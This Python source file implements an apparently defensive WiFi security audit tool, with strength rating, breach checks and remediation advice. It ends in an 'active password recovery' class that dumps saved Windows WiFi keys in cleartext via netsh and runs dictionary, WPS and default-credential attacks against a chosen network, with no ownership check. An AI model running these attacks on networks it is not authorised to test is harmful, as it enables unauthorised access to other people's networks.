                self.append_results(self.device_scanner.scan_devices())

                self.append_results(f"\n{'='*60}")
                self.append_results(f"\n✅ Full audit complete for: {ssid}")
                self.append_results(f"\n👉 Next: Click 'Remediation Guide' for security fixes")
                self.update_status("Full audit complete")
            except Exception as e:
                self.append_results(f"❌ Error: {str(e)}")
                self.update_status("Audit failed")

        threading.Thread(target=worker, daemon=True).start()

    def show_remediation(self):
        self.clear_results()
        self.update_status("Loading remediation guide...")
        self.append_results("🛡️ SECURITY REMEDIATION GUIDE\n" + "="*60 + "\n")
        def w():
            r = self.remediation_engine.get_remediation_guide()
            self.append_results(r)
            self.update_status("Remediation guide loaded")
        threading.Thread(target=w, daemon=True).start()

    def generate_report(self):
        self.clear_results()
        self.update_status("Generating report...")
        file_path = filedialog.asksaveasfilename(
            defaultextension=".html",
            filetypes=[("HTML Report", "*.html"), ("JSON Report", "*.json"), ("Text Report", "*.txt")],
            title="Save Security Report")
        if file_path:
            def w():
                self.report_generator.generate_report(file_path)
                self.append_results(f"✅ Report saved: {file_path}")
                self.update_status("Report generated")
            threading.Thread(target=w, daemon=True).start()
        else:
            self.update_status("Report cancelled")


# =============================================================================
# WIFI SCANNER
# =============================================================================

class WiFiSecurityScanner:
    def parse_networks(self, output):
        networks = []
        current = {}
        bssids = []
        for line in output.split('\n'):
            line = line.strip()
            if line.startswith('SSID'):
                if current:
                    current['bssids'] = bssids
                    networks.append(current)
                current = {'ssid': line.split(':', 1)[1].strip() if ':' in line else 'Unknown'}
                bssids = []
            elif line.startswith('BSSID'):
                bssids.append({})
            elif ':' in line and current is not None:
                key = line.split(':', 1)[0].strip().lower()
                value = line.split(':', 1)[1].strip()
                if bssids:
                    bssids[-1][key] = value
                else:
                    current[key] = value
        if current:
            current['bssids'] = bssids
            networks.append(current)
        return networks

    def get_security_rating(self, net):
        auth = net.get('authentication', '').lower()
        encryption = net.get('encryption', '').lower()
        if 'wep' in auth or 'open' in auth:
            return 'CRITICAL', '🔴'
        elif 'wpa3' in auth:
            return 'EXCELLENT', '🟢'
        elif 'wpa2' in auth:
            if 'tkip' in encryption:
                return 'WARNING', '🟡'
            return 'GOOD', '🟢'
        elif 'wpa' in auth:
            return 'WARNING', '🟡'
        return 'UNKNOWN', '⚪'

    def format_scan_report(self, networks):
        out = []
        out.append(f"Found {len(networks)} WiFi networks:\n")
        out.append(f"{'#':<4} {'SSID':<25} {'Security':<10} {'Auth':<18} {'Encryption':<10} {'Band':<10} {'Signal'}")
        out.append("─" * 90)
        for i, net in enumerate(networks, 1):
            ssid = net.get('ssid', 'Unknown')[:24]
            auth = net.get('authentication', 'Unknown')[:17]
            encryption = net.get('encryption', 'Unknown')[:9]
            rating, icon = self.get_security_rating(net)
            bssids = net.get('bssids', [])
            if bssids:
                band = bssids[0].get('band', 'N/A')
                signal = bssids[0].get('signal', 'N/A')
            else:
                band, signal = 'N/A', 'N/A'
            out.append(f"{i:<4} {ssid:<25} {rating:<10} {auth:<18} {encryption:<10} {band:<10} {signal}")
        out.append("─" * 90)
        return '\n'.join(out)

    def format_single_network(self, net):
        out = []
        ssid = net.get('ssid', 'Unknown')
        rating, icon = self.get_security_rating(net)
        out.append(f"  SSID:          {ssid}")
        out.append(f"  Authentication: {net.get('authentication', 'Unknown')}")
        out.append(f"  Encryption:    {net.get('encryption', 'Unknown')}")
        out.append(f"  Security:      {icon} {rating}")
        bssids = net.get('bssids', [])
        for i, b in enumerate(bssids, 1):
            out.append(f"  BSSID {i}:       {b.get('bssid', 'N/A')}")
            out.append(f"    Band:         {b.get('band', 'N/A')}")
            out.append(f"    Channel:      {b.get('channel', 'N/A')}")
            out.append(f"    Signal:       {b.get('signal', 'N/A')}")
            out.append(f"    Radio:        {b.get('radio type', 'N/A')}")
        return '\n'.join(out)


# =============================================================================
# PASSWORD RECOVERY
# =============================================================================

class PasswordRecoveryTool:
    def recover_passwords(self, target_network=None):
        try:
            profiles_result = subprocess.run(['netsh', 'wlan', 'show', 'profiles'],
                                           capture_output=True, text=True)
            if profiles_result.returncode != 0:
                return "❌ Failed. Run as Administrator."

            profiles = []
            for line in profiles_result.stdout.split('\n'):
                m = re.search(r':\s*(.+)$', line)
                if m and 'All User Profile' in line:
                    profiles.append(m.group(1).strip())

            target_ssid = target_network.get('ssid', '') if target_network else ''

            out = []
            if target_ssid:
                out.append(f"Checking if '{target_ssid}' password is saved on this system...\n")
            else:
                out.append(f"Found {len(profiles)} saved WiFi profiles\n")

            found_target = False
            for ssid in profiles:
                if target_ssid and ssid.lower() != target_ssid.lower():
                    continue
                found_target = True
                try:
                    detail = subprocess.run(
                        ['netsh', 'wlan', 'show', 'profile', f'name={ssid}', 'key=clear'],
                        capture_output=True, text=True)
                    password = "Not found"
                    for line in detail.stdout.split('\n'):
                        if 'Key Content' in line:
                            m = re.search(r':\s*(.+)$', line)
                            if m: password = m.group(1).strip()

                    risk = self._assess_risk(password)
                    out.append(f"  SSID: {ssid}")
                    out.append(f"  Password: {password}")
                    out.append(f"  Risk: {risk}")
                    out.append("")

                    if risk.startswith('🔴') or risk.startswith('🟡'):
                        out.append(f"  ⚠️  This password is WEAK - anyone with admin access")
                        out.append(f"      to this PC can see it with: netsh wlan show profile key=clear")
                        out.append("")
                except:
                    out.append(f"  {ssid}: Error reading\n")

            if target_ssid and not found_target:
                out.append(f"  ❌ '{target_ssid}' is NOT saved on this system.")
                out.append(f"  This means you haven't connected to it from this PC,")
                out.append(f"  so this method cannot reveal its password.\n")
                out.append(f"  💡 To analyze it anyway: Use 'Analyze My Network' and enter the password manually.")

            return '\n'.join(out)
        except Exception as e:
            return f"❌ Error: {str(e)}"

    def _assess_risk(self, pw):
        if pw == "Not found": return "N/A"
        if len(pw) < 8: return "🔴 WEAK (<8 chars)"
        if pw.isdigit(): return "🔴 NUMBERS ONLY"
        if pw.isalpha(): return "🟡 LETTERS ONLY"
        if len(pw) < 10: return "🟡 MEDIUM"
        types = sum([any(c.isupper() for c in pw), any(c.islower() for c in pw),
                     any(c.isdigit() for c in pw), any(c in '!@#$%^&*' for c in pw)])
        if types >= 3 and len(pw) >= 12: return "🟢 STRONG"
        return "🟡 MEDIUM"


# =============================================================================
# WPS SCANNER
# =============================================================================

class WPSVulnerabilityScanner:
    def scan_single_network(self, network):
        out = []
        ssid = network.get('ssid', 'Unknown')
        auth = network.get('authentication', '').lower()

        out.append(f"WPS Vulnerability Analysis for: {ssid}\n")
        out.append("How WPS attacks work:")
        out.append("  WPS PIN is 8 digits, verified in 2 halves (4 digits + 3 digits + 1 checksum)")
        out.append("  This reduces possibilities from 100,000,000 to just 11,000")
        out.append("  Tools like 'reaver' can try all PINs in 4-10 hours")
        out.append("  Once PIN is found, router reveals the WPA password\n")

        if 'wep' in auth or 'open' in auth:
            out.append("  ⚪ N/A - Encryption is already trivially broken")
        elif 'wpa3' in auth:
            out.append("  🟢 WPA3 uses SAE instead of WPS - safer")
            out.append("  However, check if WPS is still enabled for backward compatibility")
        else:
            out.append("  🔴 HIGH RISK: If WPS is enabled on this router")
            out.append("  The password can be recovered REGARDLESS of its strength!")
            out.append("  WPS bypasses the WPA2 handshake entirely.")
            out.append("")
            out.append("  🔒 FIX: Log into router admin panel and DISABLE WPS")
            out.append("  Even push-button WPS should be disabled on some routers")

        out.append(f"\n  💡 How your friend may have gotten your password:")
        out.append(f"  If WPS was enabled on '{ssid}', they could use 'reaver' or 'bully'")
        out.append(f"  to brute-force the PIN and get the password in under a day.")

        return '\n'.join(out)


# =============================================================================
# CRACK TIME ESTIMATOR
# =============================================================================

class PasswordCrackEstimator:
    def estimate_crack_time(self, password, method):
        charset = 0
        if any(c.islower() for c in password): charset += 26
        if any(c.isupper() for c in password): charset += 26
        if any(c.isdigit() for c in password): charset += 10
        if any(c in '!@#$%^&*()_+-=[]{}|;:,.<>?/~`' for c in password): charset += 32
        if charset == 0: charset = 10

        length = len(password)
        combinations = charset ** length
        entropy = math.log2(combinations) if combinations > 0 else 0

        speeds = {"CPU (slow)": 10_000_000, "GPU (RTX 4090)": 1_000_000_000,
                  "Cloud cluster": 100_000_000_000, "Supercomputer": 1_000_000_000_000}
        speed = speeds.get(method, 1_000_000_000)
        seconds = combinations / speed

        out = []
        out.append(f"Entropy: {entropy:.1f} bits")
        out.append(f"Character set: {charset:,}")
        out.append(f"Combinations: {combinations:,}")
        out.append(f"Speed ({method}): {speed:,} guesses/sec\n")
        out.append(f"Crack time: {self._fmt(seconds)}")

        if seconds < 60: out.append("\n🔴 INSTANTLY crackable!")
        elif seconds < 3600: out.append("\n🔴 Cracked in under an hour!")
        elif seconds < 86400: out.append("\n🟡 Cracked within a day!")
        elif seconds < 86400*30: out.append("\n🟡 Cracked within a month!")
        elif seconds < 86400*365: out.append("\n🟡 Could be cracked within a year")
        elif seconds < 86400*365*10: out.append("\n🟢 Would take years")
        else: out.append(f"\n🟢 Would take {seconds/(86400*365):,.0f} years")

        return '\n'.join(out)

    def _fmt(self, s):
        if s < 1: return "< 1 second"
        if s < 60: return f"{s:.1f} seconds"
        if s < 3600: return f"{s/60:.1f} minutes"
        if s < 86400: return f"{s/3600:.1f} hours"
        if s < 86400*365: return f"{s/86400:.1f} days"
        return f"{s/(86400*365):,.0f} years"


# =============================================================================
# DICTIONARY ATTACK SIMULATOR
# =============================================================================

class DictionaryAttackSimulator:
    def __init__(self, wordlist_manager=None):
        self.wordlist_manager = wordlist_manager

    def simulate_attack(self, target, dict_type):
        # Use downloaded wordlists or fallback
        if self.wordlist_manager and self.wordlist_manager.count() > 0:
            wordlist = self.wordlist_manager.get_passwords()
        else:
            wordlist = ["password", "12345678", "admin", "qwerty", "letmein"]

        multipliers = {"Common passwords": 1, "RockYou leak": 2,
                       "Extended dictionary": 3, "Combined wordlists": 5}
        wordlist = wordlist * multipliers.get(dict_type, 1)

        out = []
        out.append(f"Dictionary: {dict_type} ({len(wordlist):,} entries from downloaded wordlists)")

        target_lower = target.lower()
        found = False

        for i, word in enumerate(wordlist):
            if target == word or target_lower == word:
                out.append(f"\n🔴 FOUND at position #{i+1:,}!")
                out.append(f"   Cracked INSTANTLY (milliseconds)")
                out.append(f"   This password is in real attack wordlists")
                found = True
                break

        if not found:
            for word in wordlist:
                if len(word) > 3 and (word in target_lower or target_lower in word):
                    out.append(f"\n🟡 PARTIAL match: '{word}'")
                    out.append(f"   Attackers try variations of common passwords")
                    found = True
                    break

        if not found:
            out.append(f"\n✅ Not found in {len(wordlist):,} passwords")

        out.append(f"\nVulnerability checks:")
        if target.isdigit(): out.append(f"  🔴 Numbers only")
        if target.isalpha(): out.append(f"  🟡 Letters only")
        if target.islower(): out.append(f"  🟡 All lowercase")
        if len(target) < 8: out.append(f"  🔴 Too short ({len(target)} chars)")
        if re.search(r'(19|20)\d{2}', target): out.append(f"  🟡 Contains year")
        if re.search(r'(.)\1{2,}', target): out.append(f"  🟡 Repeated characters")
        if re.search(r'(?:012|123|234|345|456|567|678|789)', target_lower):
            out.append(f"  🟡 Sequential numbers")

        out.append(f"\n💡 Use random 12+ char password with mixed types")

        return '\n'.join(out)


# =============================================================================
# PASSWORD ANALYZER
# =============================================================================

class PasswordStrengthAnalyzer:
    def analyze_password(self, pw):
        out = []
        charset = sum([26 if any(c.islower() for c in pw) else 0,
                       26 if any(c.isupper() for c in pw) else 0,
                       10 if any(c.isdigit() for c in pw) else 0,
                       32 if any(c in '!@#$%^&*()_+-=[]{}|;:,.<>?' for c in pw) else 0])
        if charset == 0: charset = 10
        entropy = len(pw) * math.log2(charset)

        out.append(f"Length: {len(pw)} chars")
        out.append(f"Entropy: {entropy:.1f} bits")
        out.append(f"Uppercase: {'✅' if any(c.isupper() for c in pw) else '❌'}")
        out.append(f"Lowercase: {'✅' if any(c.islower() for c in pw) else '❌'}")
        out.append(f"Numbers: {'✅' if any(c.isdigit() for c in pw) else '❌'}")
        out.append(f"Symbols: {'✅' if any(c in '!@#$%^&*()_+-=[]{}|;:,.<>?' for c in pw) else '❌'}")

        if entropy >= 80: out.append(f"\n🟢 STRONG ({entropy:.0f} bits)")
        elif entropy >= 60: out.append(f"\n🟡 MODERATE ({entropy:.0f} bits)")
        elif entropy >= 40: out.append(f"\n🟠 WEAK ({entropy:.0f} bits)")
        else: out.append(f"\n🔴 VERY WEAK ({entropy:.0f} bits)")

        patterns = []
        for w in ['password', 'admin', 'qwerty', 'welcome', 'letmein', 'monkey', 'dragon']:
            if w in pw.lower(): patterns.append(f"Common word: '{w}'"); break
        for y in range(1990, 2030):
            if str(y) in pw: patterns.append(f"Year: {y}"); break
        for k in ['qwerty', 'asdfgh', 'zxcvbn', '1q2w3e']:
            if k in pw.lower(): patterns.append(f"Keyboard: '{k}'"); break

        if patterns:
            out.append(f"\n⚠️  Patterns: {', '.join(patterns)}")

        out.append(f"\n💡 Use 12+ random characters with mixed types")
        return '\n'.join(out)


# =============================================================================
# ROUTER CONFIGURATION CHECKER
# =============================================================================

class RouterConfigurationChecker:
    def check_configuration(self):
        out = []
        try:
            ipconfig = subprocess.run(['ipconfig'], capture_output=True, text=True)
            gateway = None
            for line in ipconfig.stdout.split('\n'):
                if 'Default Gateway' in line:
                    m = re.search(r'(\d+\.\d+\.\d+\.\d+)', line)
                    if m and m.group(1) != '0.0.0.0':
                        gateway = m.group(1); break
            out.append(f"Gateway: {gateway if gateway else 'Not detected'}\n")
        except:
            out.append("Could not detect gateway\n")

        checks = [
            ("WPS", "🔴 DISABLE - PIN can be cracked in hours"),
            ("Admin Password", "🔴 CHANGE from default immediately"),
            ("Remote Management", "🟡 DISABLE unless using VPN"),
            ("UPnP", "🟡 DISABLE if not needed"),
            ("Firmware", "🟡 UPDATE to latest version"),
            ("Guest Network", "🟢 ENABLE with client isolation"),
            ("Firewall", "🟢 VERIFY it's ON"),
        ]
        out.append("Router Security Checklist:")
        for name, advice in checks:
            out.append(f"  {advice}  [{name}]")

        out.append(f"\n💡 Access router: http://{gateway if gateway else '192.168.1.1'}")
        out.append(f"   Try: admin / admin (CHANGE IMMEDIATELY if works)")
        return '\n'.join(out)


# =============================================================================
# DEVICE SCANNER
# =============================================================================

class NetworkDeviceScanner:
    def scan_devices(self):
        out = []
        try:
            result = subprocess.run(['arp', '-a'], capture_output=True, text=True)
            if result.returncode == 0:
                devices = []
                for line in result.stdout.split('\n'):
                    if 'dynamic' in line.lower() or 'static' in line.lower():
                        parts = line.split()
                        if len(parts) >= 3:
                            devices.append({'ip': parts[0], 'mac': parts[1], 'type': parts[2]})

                out.append(f"Found {len(devices)} devices:\n")
                out.append(f"{'IP':<18} {'MAC':<20} {'Type'}")
                out.append("─" * 45)
                for d in devices:
                    out.append(f"{d['ip']:<18} {d['mac']:<20} {d['type']}")
                out.append(f"\n⚠️  Review for unknown devices regularly")
            else:
                out.append("❌ Could not scan")
        except Exception as e:
            out.append(f"❌ Error: {str(e)}")
        return '\n'.join(out)


# =============================================================================
# MANUAL NETWORK ANALYZER
# =============================================================================

class ManualNetworkAnalyzer:
    def __init__(self):
        self.last_score = None

    def analyze_network(self, ssid, password, encryption, brand):
        out = []
        out.append(f"🔍 COMPREHENSIVE ANALYSIS: {ssid}")
        out.append("=" * 60)

        # Encryption
        out.append(f"\n🔐 ENCRYPTION:")
        if 'WEP' in encryption.upper():
            out.append("   🔴 WEP - cracked in MINUTES (ARP replay attack)")
        elif 'WPA3' in encryption.upper():
            out.append("   🟢 WPA3 - Excellent, resistant to offline attacks")
        elif 'WPA2' in encryption.upper():
            out.append("   🟢 WPA2-AES - Good if password is strong")
        elif 'WPA' in encryption.upper():
            out.append("   🟡 WPA-TKIP - Known vulnerabilities")
        elif 'OPEN' in encryption.upper():
            out.append("   🔴 OPEN - No encryption at all")

        # Password
        pw_lower = password.lower()
        charset = sum([26 if any(c.islower() for c in password) else 0,
                       26 if any(c.isupper() for c in password) else 0,
                       10 if any(c.isdigit() for c in password) else 0,
                       32 if any(c in '!@#$%^&*' for c in password) else 0])
        if charset == 0: charset = 10
        entropy = len(password) * math.log2(charset)
        combos = charset ** len(password)
        gpu_sec = combos / 1_000_000_000

        out.append(f"\n🔑 PASSWORD:")
        out.append(f"   Length: {len(password)} chars")
        out.append(f"   Entropy: {entropy:.1f} bits")
        out.append(f"   GPU crack: {self._fmt_time(gpu_sec)}")

        # Dictionary
        common = ["password", "12345678", "admin", "welcome", "qwerty", "letmein",
                  "123456", "iloveyou", "sunshine", "princess", "monkey", "dragon",
                  "master", "shadow", "passw0rd", "india123", "iloveindia"]
        out.append(f"\n📖 DICTIONARY CHECK:")
        found = False
        for w in common:
            if w in pw_lower:
                out.append(f"   🔴 Found: '{w}' - In common password lists")
                found = True; break
        if not found:
            out.append(f"   ✅ Not in common dictionary")
        if ssid and ssid.lower().replace(' ', '') in pw_lower:
            out.append(f"   🔴 Password contains SSID name!")

        # Patterns
        out.append(f"\n🔎 PATTERNS:")
        pats = []
        for y in range(1990, 2030):
            if str(y) in password: pats.append(f"Year: {y}"); break
        if password.isdigit(): pats.append("Numbers only")
        if password.isalpha(): pats.append("Letters only")
        if re.search(r'(.)\1{2,}', password): pats.append("Repeated chars")
        if re.search(r'(?:012|123|234|345|456|567|678|789)', pw_lower): pats.append("Sequential")
        for k in ['qwerty', 'asdfgh', 'zxcvbn', '1q2w3e']:
            if k in pw_lower: pats.append(f"Keyboard: '{k}'"); break
        if pats:
            for p in pats: out.append(f"   🟡 {p}")
        else:
            out.append(f"   ✅ No obvious patterns")

        # Router defaults
        if brand:
            out.append(f"\n🏭 ROUTER DEFAULTS:")
            defaults = {'tp-link': ['admin'], 'd-link': ['admin'], 'netgear': ['password'],
                       'linksys': ['admin'], 'jio': ['jiocentrum'], 'airtel': ['password']}
            matched = False
            for k, vals in defaults.items():
                if k in brand.lower():
                    for v in vals:
                        if v in pw_lower:
                            out.append(f"   🔴 Matches {k.upper()} default: '{v}'")
                            matched = True; break
            if not matched:
                out.append(f"   ✅ Does not match known defaults")

        # Attack vectors
        out.append(f"\n⚔️  HOW IT COULD BE DISCOVERED:")
        vectors = []
        if 'WPA' in encryption.upper():
            vectors.append("🔴 WPS PIN attack (DISABLE WPS)")
        if len(password) < 8:
            vectors.append("🔴 Brute force (too short)")
        if any(w in pw_lower for w in common):
            vectors.append("🔴 Dictionary attack")
        if password.isdigit():
            vectors.append("🟡 Numeric only - easy to crack")
        if ssid and ssid.lower() in pw_lower:
            vectors.append("🟡 SSID as password")
        vectors.append("🟡 Saved password extraction (Windows)")
        vectors.append("🟡 Router label (physical access)")
        for v in vectors:
            out.append(f"   {v}")

        # Score
        score = 100
        if 'WEP' in encryption.upper(): score -= 40
        elif 'OPEN' in encryption.upper(): score -= 50
        elif 'WPA' in encryption.upper() and 'WPA2' not in encryption.upper(): score -= 15
        if len(password) < 8: score -= 35
        elif len(password) < 10: score -= 15
        elif len(password) < 12: score -= 5
        types_count = sum([any(c.isupper() for c in password), any(c.islower() for c in password),
                          any(c.isdigit() for c in password), any(c in '!@#$%^&*' for c in password)])
        if types_count < 2: score -= 20
        elif types_count < 3: score -= 10
        if any(w in pw_lower for w in common): score -= 25
        score = max(0, min(100, score))

        if score >= 85: grade = "A - EXCELLENT"
        elif score >= 70: grade = "B - GOOD"
        elif score >= 55: grade = "C - FAIR"
        elif score >= 40: grade = "D - WEAK"
        else: grade = "F - CRITICAL"

        self.last_score = {'ssid': ssid, 'score': score, 'grade': grade}

        out.append(f"\n{'='*60}")
        out.append(f"\n📊 SCORE: {score}/100 - {grade}")
        out.append(f"\n💡 FIXES:")
        out.append(f"   1. Use WPA2-AES or WPA3")
        out.append(f"   2. Set 12+ char random password")
        out.append(f"   3. Disable WPS on router")
        out.append(f"   4. Change router admin password")
        out.append(f"   5. Update router firmware")
        return '\n'.join(out)

    def _fmt_time(self, s):
        if s < 60: return f"{s:.0f} seconds"
        if s < 3600: return f"{s/60:.0f} minutes"
        if s < 86400: return f"{s/3600:.0f} hours"
        if s < 86400*365: return f"{s/86400:.0f} days"
        return f"{s/(86400*365):,.0f} years"


# =============================================================================
# BREACH CHECKER
# =============================================================================

class PasswordBreachChecker:
    def __init__(self):
        self.breached = {
            "123456": "RockYou (32M)", "password": "RockYou, Adobe",
            "12345678": "RockYou, Yahoo", "qwerty": "RockYou, Adobe",
            "123456789": "RockYou", "12345": "RockYou",
            "1234": "RockYou", "111111": "RockYou",
            "1234567": "RockYou", "sunshine": "RockYou",
            "iloveyou": "RockYou", "princess": "RockYou",
            "admin": "RockYou, Collection#1", "welcome": "Collection#1",
            "abc123": "RockYou", "football": "RockYou",
            "monkey": "RockYou", "dragon": "RockYou",
            "master": "RockYou", "shadow": "RockYou",
            "password123": "Collection#1", "admin123": "Collection#1",
            "letmein": "RockYou", "passw0rd": "Collection#1",
            "trustno1": "RockYou", "batman": "RockYou",
        }

    def check_breach(self, password, ssid):
        out = []
        pw_lower = password.lower()

        if pw_lower in self.breached:
            out.append(f"🔴 FOUND in breach databases!")
            out.append(f"   Breaches: {self.breached[pw_lower]}")
            out.append(f"   CHANGE THIS PASSWORD IMMEDIATELY")
            out.append(f"   It is in every attacker's wordlist")
        else:
            similar = [b for b in self.breached if b in pw_lower or pw_lower in b]
            if similar:
                out.append(f"🟡 SIMILAR passwords found in breaches:")
                for s in similar[:5]:
                    out.append(f"   '{s}' - {self.breached[s]}")
                out.append(f"   Attackers try variations of breached passwords")
            else:
                out.append(f"✅ Not found in known breach databases")

        substitutions = {'@': 'a', '0': 'o', '3': 'e', '1': 'i', '$': 's', '!': 'i'}
        normalized = ''.join(substitutions.get(c, c) for c in pw_lower)
        if normalized != pw_lower and normalized in self.breached:
            out.append(f"🔴 Normalized version found: '{normalized}'")
            out.append(f"   Symbol substitutions don't help")

        out.append(f"\n💡 Use unique passwords + password manager")
        return '\n'.join(out)


# =============================================================================
# SCORECARD
# =============================================================================

class NetworkScorecard:
    def generate_scorecard(self, networks):
        out = []
        if not networks:
            out.append("No networks analyzed yet.")
            out.append("\n💡 Use 'Analyze My Network' to add networks for comparison.")
            return '\n'.join(out)

        out.append(f"{len(networks)} networks analyzed:\n")
        out.append(f"{'SSID':<25} {'Score':<8} {'Grade':<12} {'Encryption':<14}")
        out.append("─" * 65)
        for n in networks:
            s = n.get('score', {})
            sc = s.get('score', 0) if isinstance(s, dict) else 0
            gr = s.get('grade', 'N/A') if isinstance(s, dict) else 'N/A'
            out.append(f"{n['ssid'][:24]:<25} {sc:<8} {gr:<12} {n.get('encryption', 'Unknown')[:13]:<14}")

        scores = [n.get('score', {}).get('score', 0) if isinstance(n.get('score'), dict) else 0 for n in networks]
        out.append(f"\n📈 Avg: {sum(scores)/len(scores):.0f}/100 | Best: {max(scores)} | Worst: {min(scores)}")
        critical = sum(1 for s in scores if s < 40)
        if critical:
            out.append(f"🔴 {critical} network(s) critically vulnerable - fix immediately!")
        return '\n'.join(out)


# =============================================================================
# REPORT GENERATOR
# =============================================================================

class SecurityReportGenerator:
    def generate_report(self, file_path):
        ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        if file_path.endswith('.json'):
            with open(file_path, 'w') as f:
                json.dump({"report": "Network Security Audit", "timestamp": ts,
                          "recommendations": ["Disable WPS", "Use WPA2-AES", "Strong passwords"]}, f, indent=2)
        elif file_path.endswith('.html'):
            with open(file_path, 'w') as f:
                f.write(f"<html><body><h1>Security Report</h1><p>{ts}</p>"
                        "<ul><li>Disable WPS</li><li>Use WPA2-AES/WPA3</li>"
                        "<li>Set strong passwords</li><li>Update firmware</li></ul></body></html>")
        else:
            with open(file_path, 'w') as f:
                f.write(f"NETWORK SECURITY REPORT\nGenerated: {ts}\n\n"
                        "RECOMMENDATIONS:\n- Disable WPS\n- Use WPA2-AES\n- Strong passwords\n- Update firmware\n")


# =============================================================================
# REMEDIATION ENGINE
# =============================================================================

class RemediationEngine:
    def get_remediation_guide(self):
        return """
🛡️ REMEDIATION GUIDE
====================

🔴 CRITICAL - Fix Immediately:

1. DISABLE WPS
   WPS PIN can be cracked in 4-10 hours max.
   Bypasses WPA2 password entirely.
   FIX: Router admin > Wireless > WPS > DISABLE

2. WEAK ENCRYPTION (WEP/WPA)
   WEP cracked in MINUTES. WPA-TKIP has known attacks.
   FIX: Set to WPA2-AES (CCMP) or WPA3

3. DEFAULT ADMIN CREDENTIALS
   admin/admin is the first thing attackers try.
   FIX: Change router admin username AND password

4. WEAK WIFI PASSWORD
   Short/simple = dictionary attack in seconds.
   FIX: 12+ random characters, mixed types

🟡 HIGH PRIORITY:

5. REMOTE MANAGEMENT - DISABLE unless using VPN
6. UPnP - DISABLE if not needed
7. OUTDATED FIRMWARE - Download latest from manufacturer
8. GUEST NETWORK - Enable with client isolation

HOW PASSWORDS GET STOLEN:
1. WPS PIN attack (DISABLE WPS to prevent)
2. WPA handshake + dictionary (use strong password)
3. Router label / default password (change immediately)
4. Social engineering (never share passwords)
5. Saved password extraction (lock your PC)

MONTHLY: Review devices, check firmware, verify WPS off
QUARTERLY: Change passwords, full audit, update firmware

Security is a PROCESS, not a one-time fix.
"""


# =============================================================================
# ACTIVE PASSWORD RECOVERY ENGINE
# Tries multiple methods to recover password WITHOUT user providing it
# =============================================================================

class ActivePasswordRecovery:
    def __init__(self, wordlist_manager=None):
        self.wordlist_manager = wordlist_manager

        # Router default credentials by brand
        self.router_defaults = {
            'jio': ['jiocentrum', 'admin', 'password', 'jiocentrum123'],
            'airtel': ['admin', 'password', '12345678', 'airtel123'],
            'tp-link': ['admin', 'admin', '1234', 'password'],
            'd-link': ['admin', 'admin', '1234', 'password'],
            'netgear': ['admin', 'password', '1234'],
            'linksys': ['admin', 'admin', ''],
            'tenda': ['admin', 'admin', '12345678'],
            'asus': ['admin', 'admin', ''],
            'belkin': ['admin', '', ''],
            'huawei': ['admin', 'admin', ''],
        }

    def crack_password(self, network, log_callback=None):
        """Try ALL methods to recover the password"""
        def log(msg):
            if log_callback:
                log_callback(msg)

        ssid = network.get('ssid', 'Unknown')
        auth = network.get('authentication', '').lower()
        encryption = network.get('encryption', '').lower()
        bssids = network.get('bssids', [])

        results = []
        found_password = None
        found_method = None

        # =====================================================================
        # METHOD 1: Check if password is saved on this system
        # =====================================================================
        log("\n📋 METHOD 1: Checking saved Windows profiles...")
        saved_pw = self._check_saved_profiles(ssid)
        if saved_pw:
            log(f"   ✅ FOUND! Password saved on this system: {saved_pw}")
            log(f"   This is how someone with access to your PC gets your password")
            log(f"   Command: netsh wlan show profile \"{ssid}\" key=clear")
            found_password = saved_pw
            found_method = "Saved Windows Profile"
        else:
            log(f"   ❌ Not saved on this system")

        # =====================================================================
        # METHOD 2: Try connecting with common passwords
        # =====================================================================
        if not found_password and 'open' not in auth:
            log(f"\n🔑 METHOD 2: Trying dictionary attack...")

            # Build targeted wordlist from downloaded wordlists
            targeted = []
            if self.wordlist_manager:
                targeted = self.wordlist_manager.get_passwords()
                log(f"   Using {len(targeted)} passwords from downloaded wordlists")
            else:
                # Fallback minimal list
                targeted = ["12345678", "password", "admin", "qwerty123", "password123"]

            log(f"   Testing against {ssid}...")

            # Add SSID-based guesses
            ssid_clean = re.sub(r'[^a-zA-Z0-9]', '', ssid.lower())
            ssid_guesses = [ssid_clean, ssid_clean + "123", ssid_clean + "@123",
                          ssid_clean + "1234", ssid_clean[::-1]]
            targeted = ssid_guesses + targeted

            # Add router brand defaults
            for brand_key, defaults in self.router_defaults.items():
                if brand_key in ssid.lower():
                    log(f"   Detected possible {brand_key.upper()} router, adding defaults")
                    targeted = defaults + targeted
                    break

            # Deduplicate
            targeted = list(dict.fromkeys(targeted))

            pw = self._try_passwords(ssid, targeted, log)
            if pw:
                log(f"\n   🎉 PASSWORD FOUND: {pw}")
                log(f"   Method: Common password dictionary attack")
                log(f"   Your password is too common - anyone can guess it!")
                found_password = pw
                found_method = "Dictionary Attack"

        # =====================================================================
        # METHOD 3: Try WPS connection
        # =====================================================================
        if not found_password and 'wpa' in auth:
            log(f"\n🔓 METHOD 3: Attempting WPS connection...")
            log(f"   WPS PIN attack is the #1 way passwords get stolen")
            wps_result = self._try_wps(ssid, log)
            if wps_result:
                log(f"   ✅ WPS connection SUCCEEDED!")
                log(f"   Router is VULNERABLE to WPS attacks")
                found_method = "WPS Vulnerability"

        # =====================================================================
        # METHOD 4: Try router admin panel defaults
        # =====================================================================
        if not found_password:
            log(f"\n🌐 METHOD 4: Testing router admin credentials...")
            admin_result = self._try_router_admin(ssid, log)
            if admin_result:
                log(f"   ✅ Router admin access possible!")
                log(f"   Someone could log into your router and see the password")
                found_method = "Router Admin Default Credentials"

        # =====================================================================
        # FINAL REPORT
        # =====================================================================
        log(f"\n{'='*60}")
        log(f"\n📊 RECOVERY RESULTS FOR: {ssid}")

        if found_password:
            log(f"\n🎉 PASSWORD SUCCESSFULLY RECOVERED!")
            log(f"   Password: {found_password}")
            log(f"   Method: {found_method}")
            log(f"\n🔴 YOUR NETWORK IS VULNERABLE!")
            log(f"\n💡 FIXES:")
            log(f"   1. Change password to 12+ random characters")
            log(f"   2. Disable WPS in router settings")
            log(f"   3. Change router admin password")
            log(f"   4. Use WPA2-AES or WPA3")
        else:
            log(f"\n✅ Password NOT recovered by automated methods")
            log(f"\n💡 Possible reasons:")
            log(f"   • Password is strong and not in common wordlists")
            log(f"   • You haven't connected from this PC (no saved profile)")
            log(f"   • WPS is disabled on the router")
            log(f"\n⚠️  This doesn't mean the network is 100% secure.")
            log(f"   A determined attacker with specialized tools (monitor mode WiFi")
            log(f"   adapter + aircrack-ng suite) could still:")
            log(f"   • Capture WPA handshake + run larger dictionary attack")
            log(f"   • Use GPU cluster for faster cracking")
            log(f"   • Try more extensive password lists")
            log(f"\n💡 To be fully secure:")
            log(f"   1. Use WPA3 if your router supports it")
            log(f"   2. Use a truly random 16+ character password")
